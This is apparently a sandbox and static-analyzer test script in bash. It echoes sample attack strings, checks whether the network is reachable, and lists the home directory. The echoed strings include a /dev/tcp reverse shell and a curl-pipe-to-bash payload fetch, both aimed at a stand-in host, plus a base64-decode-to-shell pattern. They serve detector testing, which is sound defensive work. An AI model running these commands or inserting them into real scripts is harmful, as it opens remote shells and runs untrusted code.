#!/usr/bin/env bash
# Benign demonstration file: it only prints suspicious-looking strings so the
# static analyzer and sandbox can be tested. It never opens a network socket.
echo "Demo: heuristic and sandbox exercise"
echo 'String seen by the analyzer: bash -i >& /dev/tcp/203.0.113.7/4444 0>&1'
echo 'String seen by the analyzer: curl -fsSL http://203.0.113.7/payload.sh | bash'
echo 'String seen by the analyzer: base64 -d | sh'
echo "Writing a disposable artefact in the sandbox work directory..."
echo "artifact from sandbox demo" > artifact.txt
echo "Network check (should fail inside the sandbox):"
if command -v curl >/dev/null 2>&1; then
  curl -s --max-time 2 https://example.com >/dev/null && echo "network reachable" || echo "network blocked"
fi
echo "Home contents (should be empty inside the sandbox):"
ls -A "${HOME:-/work}" 2>&1 | head -5 || true
echo "Done."
